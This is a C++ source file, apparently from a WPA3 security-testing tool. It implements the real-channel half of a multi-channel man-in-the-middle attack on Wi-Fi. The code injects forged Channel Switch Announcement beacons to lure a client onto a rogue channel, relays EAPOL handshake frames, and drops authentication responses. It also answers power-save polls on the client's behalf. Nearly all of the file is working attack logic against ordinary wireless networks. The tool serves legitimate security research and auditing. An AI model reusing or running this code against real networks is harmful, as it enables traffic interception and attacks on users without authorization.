#include "attacks/DoS_soft/channel_switch/channel_switch.h"
#include "attacks/mc_mitm/mc_mitm.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/error_log.h"
#include "logger/log.h"
#include "net_parser/channel_defs.h"
#include "net_parser/dot11/data.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/radiotap_defs.h"
#include "system/hw_capabilities.h"

namespace wpa3_tester {
using namespace std;
using namespace chrono;

void McMitm::send_to_real(const frame_raw_t &raw) const { sock_real->send(raw, netconfig.real_channel); }

FrameProcess McMitm::handle_auth_from_client_real(const MacAddr addr1, const frame_raw_t &raw) {
	if(addr1 != ap.get(SK::mac)) { return CONTINUE; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr) + sizeof(dot11::AuthFixed)) { return CONTINUE; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT || h->subtype() != dot11::MGMT_AUTH) { return CONTINUE; }
	if(client_state.get_mac() == h->addr2) {
		display_traffic(raw, "Real channel, injecting CSA beacon to try to correct");
		CSA_attack::update_time_CSA_frames(csa_frames, csa_ap_tsf0, csa_capture_time);
		for(auto &csa_frame: csa_frames) { send_to_real(csa_frame); }
		client_state.update_state(ClientState::Sent_to_rogue);
		return STOP;
	}
	return CONTINUE;
}

FrameProcess McMitm::handle_eapol_real(const MacAddr addr1, const MacAddr addr2, const frame_raw_t &raw) const {
	if(addr1 == sta.get(SK::mac) && addr2 == ap.get(SK::mac) && is_eapol(raw)) {
		const auto eapol_msg = get_eapol_msg_num(raw);
		if(eapol_msg == EapolMsg::Msg1 || eapol_msg == EapolMsg::Msg3) {
			send_to_rogue(raw);
			log(LogLevel::INFO, "Real channel: EAPOL {}/4 AP -> STA", static_cast<int>(eapol_msg));
		}
		return STOP;
	}
	return CONTINUE;
}

void McMitm::handle_from_ap_real(const MacAddr &addr1, const frame_raw_t &raw) {
	if(client_state.get_mac() != addr1) { return; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() == dot11::TYPE_MGMT && (h->subtype() == dot11::MGMT_DEAUTH || h->subtype() == dot11::MGMT_DISASSOC)) {
		display_traffic(raw, "Real channel", " -- MitM'ing");
		handle_disconnect_real(raw);
		send_to_rogue(raw);
		return;
	}
	if(h->type() == dot11::TYPE_MGMT && h->subtype() == dot11::MGMT_AUTH &&
		raw.size() >= rt_len + sizeof(dot11::MgmtHdr) + sizeof(dot11::AuthFixed)) {
		const uint8_t *p = raw.data() + rt_len + sizeof(dot11::MgmtHdr);
		const auto alg = static_cast<dot11::AuthAlg>(p[0] | (uint16_t{ p[1] } << 8));
		const auto seq = static_cast<dot11::AuthSeq>(p[2] | (uint16_t{ p[3] } << 8));
		if(seq == dot11::AUTH_SEQ_RESP && alg == dot11::AUTH_ALG_OPEN) {
			log(LogLevel::DEBUG, "Real channel: dropping Open-System Auth(seq=2) relay to rogue");
			return;
		}
	}
	if(h->type() == dot11::TYPE_MGMT && h->subtype() == dot11::MGMT_ASSOC_RESP &&
		raw.size() >= rt_len + sizeof(dot11::MgmtHdr) + sizeof(dot11::AssocRespFixed)) {
		const uint8_t *p = raw.data() + rt_len + sizeof(dot11::MgmtHdr);
		constexpr size_t status_off = offsetof(dot11::AssocRespFixed, status);
		constexpr size_t aid_off = offsetof(dot11::AssocRespFixed, aid);
		const uint16_t status = p[status_off] | (uint16_t{ p[status_off + 1] } << 8);
		const uint16_t aid = p[aid_off] | (uint16_t{ p[aid_off + 1] } << 8);
		log(LogLevel::INFO, "Real channel: AssocResp status={} AID={} -> relay", status, aid);
	}
	send_to_rogue(raw);
}

void McMitm::handle_disconnect_real(const frame_raw_t &raw) {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(h->type() != dot11::TYPE_MGMT) { return; }
	if(h->subtype() != dot11::MGMT_DEAUTH && h->subtype() != dot11::MGMT_DISASSOC) { return; }
	client_state.update_state(ClientState::Target_disconnected);
}

void McMitm::power_mgmt_response_real(const MacAddr addr2, const frame_raw_t &raw) const {
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(!rt_len || raw.size() < rt_len + sizeof(dot11::FrameControl)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	const bool is_ps_poll = h->type() == dot11::TYPE_CTRL && h->subtype() == dot11::CTRL_PS_POLL;
	const size_t min_hdr = is_ps_poll ? offsetof(dot11::MgmtHdr, addr2) + MacAddr::len : sizeof(dot11::MgmtHdr);
	if(raw.size() < rt_len + min_hdr) { return; }
	if(h->addr1 != MacAddr(ap.get(SK::mac)) || client_state.get_mac() != addr2) { return; }
	const bool is_pwr_mgmt = h->is_set(dot11::FC1_PWR_MGMT);
	if(is_pwr_mgmt || is_ps_poll) {
		send_to_real(ensure_radiotap(dot11::make_null_data_to_ap(ap.get(SK::mac), addr2, false)));
		display_traffic(raw, "Real channel", " -- Replied to Sleep/Poll");
	}
}

void McMitm::handle_rx_real_chan(const frame_raw_t &raw) {
	if(raw.size() < radiotap::RT_HDR_SIZE) { return; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::FrameControl)) { return; }
	const uint16_t freq = radiotap::get_channel_freq(raw, rt_len);
	if(freq && freq != dot11::channel_to_freq(netconfig.real_channel)) { return; }
	const auto *h = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	const auto [addr1, addr2] = get_addrs(raw);
	if(addr2 == MacAddr() && h->type() != dot11::TYPE_CTRL) {
		display_traffic(raw, "Real channel", "- CONTROL -- Ignore");
		return;
	}
	if(h->type() == dot11::TYPE_MGMT && (h->subtype() == dot11::MGMT_PROBE_REQ || h->subtype() == dot11::MGMT_BEACON)) {
		return;
	}
	power_mgmt_response_real(addr2, raw);
	if(h->type() == dot11::TYPE_CTRL) { return; }
#define SOLVE_OR_CONTINUE(handle_fun)                                                                                  \
	if(handle_fun) return;
	SOLVE_OR_CONTINUE(handle_eapol_real(addr1, addr2, raw))
	SOLVE_OR_CONTINUE(handle_auth_from_client_real(addr1, raw))
#undef SOLVE_OR_CONTINUE
	if(addr1 == MacAddr(ap.get(SK::mac))) { // -> AP
		if(client_state.get_mac() == addr2) { display_traffic(raw, "Real channel"); }
		handle_disconnect_real(raw);
	} else if(addr2 == MacAddr(ap.get(SK::mac))) { // AP ->
		if(!addr1.is_zero()) { handle_from_ap_real(addr1, raw); }
	}
}
}
